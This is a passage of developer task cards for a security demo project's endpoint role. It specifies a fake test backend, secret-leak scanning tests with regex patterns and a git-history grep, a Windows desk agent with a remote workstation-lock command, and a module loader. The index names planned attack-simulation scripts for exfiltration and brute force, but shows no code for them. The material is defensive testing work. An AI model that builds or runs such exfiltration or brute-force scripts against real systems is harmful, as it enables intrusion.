# Role C task cards: Cyber, endpoint & digital access

> How to use: read `docs/00-SHARED-CONTRACT.md`, `docs/03-ROLE-C-CYBER-ENDPOINT.md` and the card you were given. Follow the pickup protocol in `docs/tasks/README.md`.
> Shared conventions for EVERY C card (do not repeat them in your head, just obey):
> - Tests live in `agent/tests/`, `portal/tests/`, `tools/tests/`, `backend/tests/` (R3). Run plain `pytest` from the repo root. Every Python file must **import on Linux** (touch `ctypes.windll`, `winreg`, `os.startfile` only inside functions that run on Windows). Windows-only tests: `@pytest.mark.skipif(sys.platform != "win32", reason="Windows only")`.
> - Agent files are **flat top-level modules inside `agent/`** (`import actions`, not `import agent.actions`), because the agent is started as `py agent\desk_agent.py` (so `agent/` is `sys.path[0]`). Every test file in `agent/tests/` starts with: `sys.path.insert(0, str(Path(__file__).resolve().parents[1]))`. Same pattern for `portal/tests/` (insert `portal/`), `tools/tests/` (insert `tools/attack/`), `backend/tests/` (insert `backend/`).
> - Backend rule files import `bvl.*` as in `from bvl.core.engine import Rule`; tests do `sys.path.insert(0, <repo>/backend)`.
> - The repo is PUBLIC (R4): never commit `.env`, tokens, salts, real passwords, real MACs. Demo credentials in this file are fake on purpose.
> - Python deps: `backend/requirements.txt` is shared; add your lines there pinned with `==` (B6.8). Use the version `pip install <pkg>` resolves to on the day, then `pip freeze | findstr <pkg>` (Windows) / `pip freeze | grep -i <pkg>` (Linux) to copy the exact version.
> - Logging in agent/portal: stdlib `logging`, format `%(asctime)s %(levelname)s %(name)s: %(message)s`, level INFO. Never `print` secrets (token, passwords).
> - Agent `emit(event)` dicts have NO `id`/`ts` (contract §11). Shape used by every agent card: `{"type", "layer": "digital", "severity", "source": "agent:<host>", "title" (<=80 chars), "host", "data": {...}}`; `DeskAgent.emit` fills `host`, `source`, `layer` if missing.
> - Command handlers have the signature `fn(args: dict) -> tuple[bool, str]` (ok, detail). `args` may arrive as `null` over JSON: normalise with `args = args or {}`.

## Index

| ID | Title | Priority | Size | Milestone | Depends on | Hardware? |
|---|---|---|---|---|---|---|
| C1.9 | Fake backend + agent test harness | must | M | C1 | B0.1 | no |
| C6.2 | No secrets in the repo: checks + test | must | S | C1 | B0.1 | no |
| C1.1 | Agent core: config, WS client, reconnect, hello, ping, dispatcher | must | L | C1 | C1.9 | no |
| C1.2 | `lock` command | must | S | C1 | C1.1 | partly (HUMAN) |
| C1.11 | Agent module plug-in point | must | M | C1 | C1.1 | no |
| C1.3 | Session monitor (`auth.lock` / `auth.unlock`) | must | M | C1 | C1.1, C1.2 | partly (HUMAN) |
| C3.4 | Rule helpers: `c_common.py` + `fakes_c.py` | must | S | C2 | B0.1 | no |
| C2.1 | Portal users: PBKDF2 hashes, `portal_users.yaml`, `hashpw.py` | must | M | C2 | B0.1 | no |
| C2.2 | Portal login flow + presence check (fail closed) | must | L | C2 | C2.1, C1.9 | no |
| C2.3 | Portal chat page (mock answers) + logout | must | S | C2 | C2.2 | no |
| C3.1 | `LoginVsBodyRule` | must | L | C2 | C3.4, B1.5 (or fallback in `c_common.py`) | no |
| C4.1 | Attack scripts: `_safety.py` | must | S | C2 | B0.1 | no |
| C4.2 | `remote_login.py` | must | S | C2 | C4.1, C2.2 | no |
| C6.1 | Review B's token checks + security tests | must | S | C2 | B1.6, B1.7 | no |
| C2.4 | Scenario 3 in sim mode: end-to-end runbook | must | M | C2 | C2.3, C3.1, C4.2, B1.9, B1.10, C1.2 | partly (HUMAN) |
| C1.4 | `suspend` / `resume` commands | should | S | C3 | C1.1 | no |
| C1.5 | `isolate` command | should | L | C3 | C1.1 | partly (HUMAN) |
| C1.6 | `release` command | should | M | C3 | C1.5, C1.4 | partly (HUMAN) |
| C1.7 | Failsafe auto-release + `agent/release.ps1` | should | M | C3 | C1.6 | partly (HUMAN) |
| C1.8 | Exfiltration monitor + `config/allowlist.yaml` | should | L | C3 | C1.1 | partly (HUMAN) |
| C3.2 | `ExfilRule` | should | M | C3 | C3.4, B1.5 | no |
| C4.3 | `sink_server.py` | should | S | C3 | C4.1 | no |
| C4.4 | `exfil.py` (the "malware") | should | S | C3 | C4.1, C4.3 | no |
| C1.12 | HUMAN: DESK-01 verification pass (lock, isolate/release, exfil) | should | M | C3 | C1.7, C1.8, C4.4 | yes |
| C3.5 | Scenario 6 in sim mode: end-to-end runbook | should | M | C3 | C3.2, C1.12, B1.9 | partly (HUMAN) |
| C2.6 | Portal rate limiting / lockout | should | M | SUN10 | C2.2 | no |
| C3.3 | `BruteforceRule` | should | M | SUN10 | C3.4 | no |
| C4.5 | `bruteforce.py` + `small.txt` | should | S | SUN10 | C4.1, C2.6 | no |
| C6.3 | Honest limits answers for the pitch | must | S | SUN10 | none | no |
| C6.5 | Review D's NIST CSF 2.0 mapping | should | S | SUN10 | D6.1, D6.2 | no |
| C1.10 | Real Windows Security log reader (+ feeds Login-vs-Body) | stretch | M | SUN10 | C1.3, C3.1 | partly (HUMAN) |
| C6.4 | Threat model of our own product (STRIDE) | stretch | M | SUN10 | C6.3 | no |

---

## C1.9 · Fake backend + agent test harness
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** M · **Milestone:** C1 · **Hardware:** no
**Depends on:** B0.1 (repo tree) · **Blocks:** C1.1 and every other agent/portal card that tests against a backend
**Covers (old IDs):** C1.9 (new ID; the role file's "fake WebSocket server" under "When you are blocked")
**Read first:** contract §12.1 (REST), §12.2 (`/ws/agent`); role C "Dependencies" and "When you are blocked"

### Goal
A stand-in for B's backend so the agent, portal and attack scripts can be built and tested before B is ready: one FastAPI app that speaks `/ws/agent`, `POST /api/events`, `POST /api/auth/check`, with a switch for allow/deny. Used by pytest (in a thread) and by humans (standalone).

### Files
- Create: `agent/tests/fake_backend.py`, `agent/tests/conftest.py`, `agent/tests/test_fake_backend.py`, `agent/tests/__init__.py` is NOT needed (do not create it)
- Modify: `backend/requirements.txt` (add pinned `websockets`, `psutil`, `pyyaml`, `httpx`; keep existing lines; `fastapi` and `uvicorn` are already there from B)
- Do NOT touch: any other file

### Interface (exact)
```python
# agent/tests/fake_backend.py
class FakeBackend:
    def __init__(self, token: str = "test-token", port: int = 0, decision: str = "allow") -> None
        # port 0 = pick a free port at start(); decision is "allow" or "deny"
    port: int                      # real port after start()
    token: str
    decision: str                  # read by /api/auth/check, changeable at any time
    received: list[dict]           # every JSON message received on /ws/agent (hello, ping, event, cmd_result), in order
    events: list[dict]             # every event dict received via ws {"kind":"event"} OR POST /api/events (no id/ts added)
    auth_checks: list[dict]        # every body POSTed to /api/auth/check
    rest_log: list[dict]           # {"path", "auth_ok": bool, "body": dict} for each POST /api/events and /api/auth/check
    def start(self) -> None        # starts uvicorn in a daemon thread, returns when the socket accepts connections
    def stop(self) -> None         # sets server.should_exit, joins the thread (<= 5 s)
    def send_cmd(self, host: str, cmd: str, args: dict | None = None) -> str
        # thread-safe; sends {"kind":"cmd","cmd_id":"c_<4 hex>","cmd":cmd,"args":args or {}} to the connected agent for `host`; returns cmd_id; raises RuntimeError if that host is not connected
    def wait_for(self, predicate, timeout: float = 5.0) -> dict | None
        # polls self.received every 50 ms; returns the first message for which predicate(msg) is True, else None
    def connected_hosts(self) -> list[str]
```
HTTP/WS behaviour of the app inside `FakeBackend`:
| Route | Behaviour |
|---|---|
| `WS /ws/agent` | Accept. First message must be `{"kind":"hello","host":...,"token":...}`. If `token != self.token`: close with code **4401**. Else reply `{"kind":"welcome"}`. Then record every message in `received`; `{"kind":"ping"}` → reply `{"kind":"pong"}`; `{"kind":"event","event":{...}}` → append the event dict to `events`. Remember the socket per `host` for `send_cmd` |
| `POST /api/events` | Requires header `Authorization: Bearer <token>` else HTTP 401 `{"detail":"unauthorized"}`. Appends body to `events`, returns `{"id":"e_fake<6 hex>"}` |
| `POST /api/auth/check` | Same bearer check. Body `{user, source_ip, kind, host_hint?}` appended to `auth_checks`. Returns `{"decision": self.decision, "reason": "..."}` where reason is `"Login verified by physical presence"` for allow, `"No one is physically at DESK-01"` for deny |
| `POST /fake/decision` | Body `{"decision":"allow"\|"deny"}` sets `self.decision`. No auth (dev tool) |
| `POST /fake/cmd` | Body `{"host","cmd","args"}` → `send_cmd`, returns `{"cmd_id"}` |
| `GET /fake/log` | Returns `{"received": [...], "events": [...], "auth_checks": [...]}` |
Standalone CLI: `py agent\tests\fake_backend.py --port 8000 --token <tok> --decision deny`. While running, a background thread reads stdin lines: `a` → decision allow, `d` → decision deny, `s` → print counts; each change prints `decision is now ALLOW` / `decision is now DENY`.
`agent/tests/conftest.py` provides pytest fixture `fake_backend` (function scope): creates `FakeBackend(token="test-token")`, `start()`, yields it, `stop()`.

### Steps
1. Add the deps to `backend/requirements.txt` (pinned), then `py -3.12 -m pip install -r backend\requirements.txt`.
2. Write `fake_backend.py`: build the FastAPI app inside `FakeBackend.__init__` (closures over `self`). Pick a free port with `socket.socket().bind(("127.0.0.1", 0))` when `port == 0`, close the probe socket, pass the number to `uvicorn.Config(app, host="127.0.0.1", port=port, log_level="warning")`. Run `uvicorn.Server(config).run()` in a `threading.Thread(daemon=True)`; `start()` waits (poll `server.started`, up to 5 s).
3. For `send_cmd` from another thread: keep the server's event loop (`asyncio.get_running_loop()` captured inside the WS handler) and use `asyncio.run_coroutine_threadsafe(ws.send_json(msg), loop).result(timeout=2)`.
4. Standalone `main()` with `argparse` (`--port` default 8000, `--token` default `test-token`, `--decision` default `allow`), binding `0.0.0.0` in standalone mode (`FakeBackend(..., host="0.0.0.0")`: add an optional `host: str = "127.0.0.1"` kwarg).
5. Write `test_fake_backend.py` (below) and `conftest.py`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_fake_backend.py -q` → all pass, tests: (1) hello with the right token gets `welcome`; (2) hello with a wrong token closes with code 4401 (`websockets` raises `ConnectionClosed` with `.rcvd.code == 4401`); (3) ping gets pong; (4) `send_cmd("DESK-01","lock")` arrives at a test client as `{"kind":"cmd","cmd":"lock","args":{},"cmd_id":"c_xxxx"}`; (5) `POST /api/auth/check` returns allow, then after `POST /fake/decision {"decision":"deny"}` returns deny; (6) `POST /api/events` without bearer → 401, with bearer → 200 and stored; (7) `stop()` then `start()` again on the same `port` works.
- [ ] `python -c "import sys; sys.path.insert(0,'agent/tests'); import fake_backend"` exits 0 on Linux.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Pure Python; the tests use the `websockets` client and `httpx` against `127.0.0.1`.

### HUMAN steps (if any)
none

### Out of scope
The agent itself (C1.1). Any real policy logic. Any dashboard.

### Gotchas
- Verify the `websockets` API against the installed version: `websockets.connect(url)` works as `async with` in all recent versions; close code is `exc.rcvd.code` in >=13 (older: `exc.code`).
- `uvicorn.Server.run()` installs signal handlers only in the main thread; in a thread it is fine, but do not call `server.run()` from the pytest main thread.
- Restart on the same port: set `config` with `port=<same>`; uvicorn sets `SO_REUSEADDR`, so it works right after `stop()`.

### If blocked
If uvicorn-in-a-thread is flaky on Windows, use `websockets.serve` for the WS part only (tests for the agent need only that) and skip the REST routes (C2.2 then uses its own fake client, see C2.2).

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "fake backend for agent/portal tests", "check the allow/deny toggle and the 4401 close".

---

## C6.2 · No secrets in the repo: checks + test
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C1 · **Hardware:** no
**Depends on:** B0.1 (`.gitignore`, `.env.example`) · **Blocks:** none
**Covers (old IDs):** C6.2
**Read first:** contract §15 (`.env`), §17; R4

### Goal
Prove (and keep proving) that no token, salt or real password is in git, and that `.env.example` holds obviously fake values. The repo is public already.

### Files
- Create: `tools/tests/test_no_secrets.py`
- Modify: none (if `.env.example` or `.gitignore` is wrong, open an issue for B; do not edit B's files)
- Do NOT touch: `.env.example`, `.gitignore`, `.github/`

### Interface (exact)
`tools/tests/test_no_secrets.py` contains these tests (all skip with `pytest.skip` if `git` is not installed or the folder is not a git work tree):
1. `test_env_not_tracked`: `git ls-files .env` prints nothing.
2. `test_gitignore_has_env`: `.gitignore` has a line exactly `.env`.
3. `test_env_example_values_are_fake`: parse `.env.example` (`KEY=VALUE` lines); for `BVL_TOKEN` and `BVL_SALT` the value must NOT match `^[0-9a-f]{32}$` (a real value is 32 hex chars). Example values must look like `change-me-...` or `<generate...>`.
4. `test_no_real_secret_in_tracked_files`: for every path from `git ls-files` (skip binaries: read as UTF-8 with `errors="ignore"`, skip files > 1 MB), no line matches `(BVL_TOKEN|BVL_SALT)\s*[:=]\s*["']?[0-9a-f]{32}\b`.
5. `test_portal_users_only_hashes`: if `config/portal_users.yaml` exists, every `password_hash` value matches `^pbkdf2_sha256\$\d+\$[0-9a-f]{32}\$[0-9a-f]{64}$` and no key named `password` exists.

### Steps
1. Write the test file using `subprocess.run(["git", ...], capture_output=True, text=True, cwd=<repo root>)`; repo root = `Path(__file__).resolve().parents[2]`.
2. Run the one-off history check, and put the result in the PR description:
   - PowerShell: `git log --all -p | Select-String -Pattern "BVL_(TOKEN|SALT)\s*[:=]\s*[0-9a-f]{32}"`
   - bash: `git log --all -p | grep -E "BVL_(TOKEN|SALT)\s*[:=]\s*[0-9a-f]{32}"`
   Expected: no output. If there IS output, a secret leaked: tell the team now; the secret must be rotated (generate a new `.env`), because deleting the commit does not help on a public repo.

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_no_secrets.py -q` → all pass (test 5 passes or is skipped while the file does not exist yet).
- [ ] The one-off `git log` command above prints nothing.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Pure Python + git. To see the test bite: temporarily add a line `BVL_TOKEN=0123456789abcdef0123456789abcdef` to a scratch tracked file locally, run test 4 (must fail), then undo. Never commit that.

### HUMAN steps (if any)
none

### Out of scope
gitleaks CI (B6.7). Rotating secrets.

### Gotchas
- `.env.example` is owned by B (B0.1); if it contains a real-looking value, report it in the PR and ask B.
- On Windows, git prints paths with `/`; do not rely on `os.sep`.

### If blocked
If `git` is missing in CI, the tests skip; that is acceptable.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "secret-hygiene tests", "paste result of the git-log history check".

---

## C1.1 · Agent core: config, WS client, reconnect, hello, ping, dispatcher
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** L · **Milestone:** C1 · **Hardware:** no
**Depends on:** C1.9 (fake backend) · **Blocks:** C1.2, C1.3, C1.4, C1.5, C1.8, C1.10, C1.11
**Covers (old IDs):** C1.1 (plus the "Run model" section of role C: `agent.yaml`, requirements, README)
**Read first:** contract §12.2 (`/ws/agent`), §17; role C §C-1 "Run model"

### Goal
`py agent\desk_agent.py` starts an agent that connects to the backend, says hello, survives backend restarts, pings every 5 s, forwards events and executes `cmd` messages by calling registered handlers. Later cards plug commands and tickers into it.

### Files
- Create: `agent/desk_agent.py`, `agent/agent.yaml`, `agent/README.md`, `agent/requirements.txt`, `agent/tests/test_desk_agent.py`
- Modify: none
- Do NOT touch: `agent/modules/usb_monitor.py` (D), `agent/release.ps1` (C1.7)

### Interface (exact)
`agent/agent.yaml` (create exactly this; later cards read these keys, do not rename):
```yaml
backend_ws: ws://192.168.43.10:8000/ws/agent
soc_ip: 192.168.43.10
host: DESK-01
user: ana
token_env: BVL_TOKEN          # read from .env next to the repo root
isolation_failsafe_min: 10
exfil:
  min_rate_bps: 2000000       # 2 MB/s
  sustain_s: 3
  sample_s: 1.0
modules: [usb_monitor]        # optional modules from agent/modules/<name>.py (C1.11)
module_cfg: {}                # optional per-module config: {usb_monitor: {...}} (C1.11)
windows_security_log: false   # true enables C1.10 (needs elevation)
```
`agent/requirements.txt`: `psutil`, `websockets`, `pyyaml` (pinned `==`, same versions as in `backend/requirements.txt`).
```python
# agent/desk_agent.py
AGENT_VERSION = "0.2.0"
def load_config(path: str | Path) -> dict          # yaml.safe_load; missing keys filled with the defaults above; raises ValueError("missing backend_ws") if backend_ws absent
def load_env(repo_root: Path) -> None              # parse <repo_root>/.env lines KEY=VALUE (ignore blank and '#' lines, strip quotes) into os.environ using setdefault
def backoff_delay(attempt: int) -> float           # attempt 0,1,2,3,4,5.. -> 1,2,4,8,10,10 seconds (min(10, 2**attempt))
class DeskAgent:
    def __init__(self, cfg: dict, token: str, *, ping_period_s: float = 5.0, backoff=backoff_delay) -> None
    host: str                                      # cfg["host"]
    last_lock_cmd_ts: float | None                 # set by the lock handler (C1.2)
    def emit(self, event: dict) -> None            # THREAD-SAFE; fills host/source/layer/severity("info") defaults; puts into a queue.Queue(maxsize=200); if full: drop and log WARNING
    def register_command(self, name: str, fn) -> None            # fn(args: dict) -> (ok: bool, detail: str); duplicate name -> ValueError
    def add_ticker(self, name: str, fn, period_s: float) -> None # fn() called every period_s in a worker thread; exceptions caught + logged, never stop the loop
    def capabilities(self) -> list[str]            # registered command names, in registration order
    def last_emit_ts(self, type: str) -> float | None   # time.time() of the last emit() of that event type
    async def run(self) -> None                    # forever: connect -> hello -> serve; on any error/close wait backoff(attempt) and retry
    def stop(self) -> None                         # makes run() return
def build_agent(cfg: dict, token: str) -> DeskAgent  # creates the agent and registers built-in commands/tickers; later cards add one line each here
def main(argv: list[str] | None = None) -> int     # --config <path> (default: agent.yaml next to desk_agent.py); loads .env from repo root (parent of agent/); token = os.environ[cfg["token_env"]]; exit code 2 and message "BVL_TOKEN missing (set it in .env)" if absent
```
Wire protocol (contract §12.2, copy exactly):
- Agent sends first: `{"kind":"hello","host":"DESK-01","token":"<BVL_TOKEN>","agent_version":"0.2.0","capabilities":["lock","isolate","release","suspend","resume"]}` (list = `capabilities()` at connect time).
- Server replies `{"kind":"welcome"}` (wait up to 5 s) or closes with code 4401.
- Agent then sends `{"kind":"ping"}` every `ping_period_s`; server answers `{"kind":"pong"}` (ignore it).
- Events: `{"kind":"event","event":{...}}`.
- Server -> agent: `{"kind":"cmd","cmd_id":"c_ab12","cmd":"lock","args":{}}`. Agent answers `{"kind":"cmd_result","cmd_id":"c_ab12","ok":true,"detail":"..."}`. Unknown cmd -> `ok:false, detail:"unknown command: <cmd>"`. Handler raising -> `ok:false, detail:"error: <ExceptionType>: <message>"`. The backend times out after **5 s**, so handlers must return within about 4 s.

### Steps
1. Create `agent.yaml`, `requirements.txt` as above; `README.md` with: purpose (1 line), setup (`py -3.12 -m venv .venv`, `.venv\Scripts\python.exe -m pip install -r agent\requirements.txt`), run (`Start-Process powershell -Verb RunAs` then `cd <repo>; .venv\Scripts\python.exe agent\desk_agent.py`; must be an **elevated PowerShell in the logged-in user's session**, NOT a service), how to run against the fake backend (C1.9), and a table of commands and config keys (extend as cards land).
2. Implement `load_config`, `load_env`, `backoff_delay`.
3. Implement `DeskAgent` with `asyncio`: `run()` loop: `async with websockets.connect(cfg["backend_ws"], open_timeout=5, ping_interval=None) as ws` -> send hello -> `await asyncio.wait_for(ws.recv(), 5)` must be `{"kind":"welcome"}` -> `attempt = 0` -> run four concurrent tasks (`asyncio.gather` with cancellation on first failure): `_recv_loop` (dispatch `cmd` via `await asyncio.to_thread(handler, args)` so a slow PowerShell call never blocks pings), `_ping_loop`, `_sender_loop` (drain the `queue.Queue` with `get_nowait`, `await asyncio.sleep(0.05)` when empty, `await ws.send(json.dumps(...))`), `_ticker_loops` (one task per ticker: `await asyncio.sleep(period)`, `await asyncio.to_thread(fn)` inside try/except). On `ConnectionClosed`/`OSError`/`TimeoutError`: log WARNING with the close code, `await asyncio.sleep(self._backoff(attempt))`, `attempt += 1`. Close code 4401: log ERROR "backend rejected the token (4401)" and keep retrying.
4. `main()`: set up logging, parse args, call `build_agent`, `asyncio.run(agent.run())`, handle `KeyboardInterrupt` quietly (exit 0).
5. Write tests (below). Use `DeskAgent(cfg, "test-token", ping_period_s=0.2, backoff=lambda n: 0.1)` and run it in a background thread: `threading.Thread(target=lambda: asyncio.run(agent.run()), daemon=True)`; stop with `agent.stop()`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_desk_agent.py -q` → all pass, tests: (1) `backoff_delay` for attempts 0..6 equals `[1,2,4,8,10,10,10]`; (2) hello received by the fake backend has the exact keys `kind, host, token, agent_version, capabilities`, `agent_version == "0.2.0"`, and capabilities equal the registered command names; (3) a ping arrives within 1 s when `ping_period_s=0.2`; (4) `fake_backend.send_cmd("DESK-01","echo",{"x":1})` with a registered `echo` handler returns a `cmd_result` with `ok true`, same `cmd_id`, and the handler's detail; (5) unknown command -> `ok false`, detail starts `unknown command`; (6) handler raising `RuntimeError("boom")` -> `ok false`, detail contains `boom`, agent keeps running; (7) `agent.emit({"type":"auth.unlock","title":"t","data":{"user":"ana"}})` arrives as `{"kind":"event","event":{...}}` with `host == "DESK-01"` and `source == "agent:DESK-01"`; (8) wrong token -> backend sees close 4401 and agent keeps retrying (hello seen at least twice within 2 s); (9) **backend restart**: `fake_backend.stop()`, wait 0.5 s, `fake_backend.start()` on the same port -> a second hello arrives within 3 s; (10) a ticker (`add_ticker("t", fn, 0.1)`) whose fn raises is still called again; (11) `load_config` of the repo's `agent/agent.yaml` returns `host == "DESK-01"` and `exfil["sample_s"] == 1.0`.
- [ ] `python -c "import sys; sys.path.insert(0,'agent'); import desk_agent"` exits 0 on Linux.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
All tests use `fake_backend` from C1.9 (fixture in `agent/tests/conftest.py`). Manual: terminal 1 `py agent\tests\fake_backend.py --port 8000 --token test-token`; terminal 2 `set BVL_TOKEN=test-token` (PowerShell: `$env:BVL_TOKEN="test-token"`) then `py agent\desk_agent.py --config agent\agent.yaml` after pointing `backend_ws` at `ws://127.0.0.1:8000/ws/agent` in a **copy** of the yaml (`agent\agent.local.yaml`, do not commit).

### HUMAN steps (if any)
none (first real connection is in C1.2's HUMAN step).

### Out of scope
lock/isolate/suspend handlers (C1.2, C1.4, C1.5), session monitor (C1.3), module loading (C1.11), exfil (C1.8).

### Gotchas
- Blocking calls (subprocess, psutil loops) must never run on the asyncio loop: always `asyncio.to_thread`.
- `emit` is called from worker threads (tickers, modules): never touch asyncio objects inside it.
- JSON `"args": null` is legal: `args or {}`.
- Windows consoles: keep log lines ASCII.
- Do not catch `asyncio.CancelledError` as a normal error.

### If blocked
If `websockets` API differs, read `python -c "import websockets; print(websockets.__version__)"` and the installed package docs; the legacy `websockets.legacy.client.connect` has the same call shape.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "agent core + yaml + README", "check reconnect after backend restart (test 9)".

---

## C1.2 · `lock` command
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C1 · **Hardware:** partly (HUMAN step on DESK-01)
**Depends on:** C1.1 · **Blocks:** C1.3, C2.4
**Covers (old IDs):** C1.2
**Read first:** contract §12.2; role C C1.2, "Run model"

### Goal
The agent locks the Windows session when it receives `lock`. This is the visible "block" of scenarios 3 and 4.

### Files
- Create: `agent/actions.py`, `agent/tests/test_actions.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: register `lock`)
- Do NOT touch: anything else

### Interface (exact)
```python
# agent/actions.py
def lock_workstation() -> tuple[bool, str]
    # win32: ok = bool(ctypes.windll.user32.LockWorkStation()) ; True -> (True, "workstation locked"); False -> (False, "LockWorkStation failed (error <ctypes.GetLastError()>)")
    # other OS: (False, "lock not supported on this OS")
# agent/desk_agent.py, inside build_agent:
def cmd_lock(args: dict) -> tuple[bool, str]:
    ok, detail = actions.lock_workstation()
    if ok: agent.last_lock_cmd_ts = time.time()
    return ok, detail
agent.register_command("lock", cmd_lock)
```
`ctypes.windll` is referenced ONLY inside `lock_workstation()` under `if sys.platform == "win32":`.

### Steps
1. Create `actions.py` with `lock_workstation`.
2. Register `lock` in `build_agent`; `last_lock_cmd_ts` is set only on success.
3. Tests with `monkeypatch`: on Linux `lock_workstation()` returns `(False, "lock not supported on this OS")`; with `sys.platform` patched to `"win32"` and a fake `ctypes.windll` (`types.SimpleNamespace(user32=SimpleNamespace(LockWorkStation=lambda: 1))` injected via `monkeypatch.setattr(ctypes, "windll", ..., raising=False)`) it returns `(True, "workstation locked")`; with the fake returning 0 it returns `ok False`. Test that `cmd_lock` success sets `agent.last_lock_cmd_ts` (build the agent via `build_agent(cfg, "t")` with the patched function). Test via fake backend: `send_cmd("DESK-01","lock")` returns `cmd_result` (ok False on Linux with the "not supported" detail) and `"lock" in hello.capabilities`.
4. Windows-only test (skipif not win32): `lock_workstation` is callable and returns a `tuple[bool,str]` — do NOT call it for real in CI (it would lock the runner); only assert `callable`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_actions.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.
- [ ] HUMAN step below observed on DESK-01.

### How to test without hardware
Fake backend + monkeypatched ctypes (above).

### HUMAN steps (if any)
On DESK-01, elevated PowerShell, user logged in:
1. `cd <repo>; $env:BVL_TOKEN="<token from .env>"; .venv\Scripts\python.exe agent\desk_agent.py --config agent\agent.local.yaml` (yaml points at the SOC or at the fake backend).
2. Fake backend: `curl.exe -s -X POST http://<backend>:8000/fake/cmd -H "Content-Type: application/json" -d "{\"host\":\"DESK-01\",\"cmd\":\"lock\"}"` (real backend: dashboard "Lock" button or `POST /api/control/lock`).
3. Expected: the Windows lock screen appears within 1 s; agent log shows `cmd lock -> ok=True detail=workstation locked`; the backend received `cmd_result ok true`.
4. Unlock with the Windows password; the agent keeps running.

### Out of scope
Detecting lock/unlock (C1.3). Dashboard button (B2.x).

### Gotchas
- `LockWorkStation` works only from the interactive session: the agent must be started from the logged-in user's PowerShell, never as a service/Scheduled Task as SYSTEM.
- Do not call it from CI or in a unit test without the monkeypatch.

### If blocked
If the lock does nothing: confirm you are in the console session (not an SSH/`psexec -s` shell); fall back to `rundll32.exe user32.dll,LockWorkStation` via `subprocess.run(..., timeout=3)` as a second attempt inside `lock_workstation`.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "lock command", "paste the HUMAN step result (screen locked, cmd_result ok)".

---

## C1.11 · Agent module plug-in point
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** M · **Milestone:** C1 · **Hardware:** no
**Depends on:** C1.1 · **Blocks:** D3.1 (USB monitor), D3.4
**Covers (old IDs):** C1.11 (role C section C-1.3)
**Read first:** contract §12.2 (`capabilities`); role C §C-1.3

### Goal
D's `usb_monitor` (and any future module) plugs into the agent by dropping `agent/modules/<name>.py` and listing it in `agent.yaml` `modules:`. Deliver this early so D can build against it.

### Files
- Create: `agent/modules/__init__.py` (empty), `agent/modules/base.py`, `agent/module_loader.py`, `agent/tests/test_module_loader.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: call the loader)
- Do NOT touch: `agent/modules/usb_monitor.py` (D)

### Interface (exact)
```python
# agent/modules/base.py   (documentation + optional base class; modules may inherit or just duck-type)
from typing import Callable
class AgentModule:
    name: str = "base"
    def __init__(self, host: str, cfg: dict, emit: Callable[[dict], None]) -> None: ...
    def tick(self) -> None: ...   # called every 1.0 s; must return within 100 ms; exceptions caught + logged, never crash the agent
    def commands(self) -> dict[str, Callable[[dict], tuple[bool, str]]]:
        return {}               # optional extra agent commands, e.g. {"usb_block": fn}; each returns (ok, detail)
```
Each module file `agent/modules/<name>.py` defines `MODULE = <ClassName>`; the agent instantiates `MODULE(host, cfg, emit)`.
```python
# agent/module_loader.py
def load_modules(names: list[str], host: str, module_cfg: dict, emit, package: str = "modules") -> list:
    # for each name: importlib.import_module(f"{package}.{name}"); inst = mod.MODULE(host, module_cfg.get(name, {}), emit)
    # ImportError / AttributeError(MODULE missing) / exception in __init__ -> log ERROR "module <name> skipped: <reason>", continue with the others
    # returns the list of instances that loaded
def register_modules(agent, modules: list) -> None:
    # for each module: agent.add_ticker("module:<name>", safe_tick, 1.0) where safe_tick calls m.tick(), logs WARNING "module <name> tick took <ms> ms (limit 100)" if > 100 ms, and never raises
    # for each (cmd, fn) in m.commands().items(): if cmd already registered -> log WARNING "command <cmd> from <name> ignored (duplicate)"; else agent.register_command(cmd, fn)
```
In `build_agent`: `register_modules(agent, load_modules(cfg["modules"], cfg["host"], cfg.get("module_cfg", {}), agent.emit))`. Module commands appear in `agent.capabilities()` and so in the `hello` message, dispatched like built-ins. `emit(event)` takes an event dict without `id`/`ts` and goes over `/ws/agent` as `{"kind":"event","event":...}` with `host` set.

### Steps
1. Create the files above. The loader must work when `agent/` is on `sys.path` (desk_agent.py inserts `Path(__file__).parent` at `sys.path[0]` on startup if missing).
2. Test fixture: in the test, create a temp package with `tmp_path`: `tmp_path/"fixmods"/"__init__.py"`, `dummy.py` (class `Dummy` with `name="dummy"`; `tick()` emits `{"type":"usb.inserted","title":"dummy tick","data":{"n": <counter>}}`; `commands()` returns `{"dummy_cmd": lambda a: (True, "dummy ok")}`; `MODULE = Dummy`), `boom.py` (`tick()` raises `RuntimeError`), `broken.py` (`MODULE` missing), `badinit.py` (`__init__` raises). `monkeypatch.syspath_prepend(tmp_path)` and call `load_modules([...], "DESK-01", {}, emit, package="fixmods")`.
3. Test agent integration: build the agent with `cfg["modules"]=[]`, then call `register_modules(agent, [dummy_instance])`, run the agent against `fake_backend`, assert events arrive and `dummy_cmd` works via `send_cmd`.

### Acceptance criteria (all must pass)
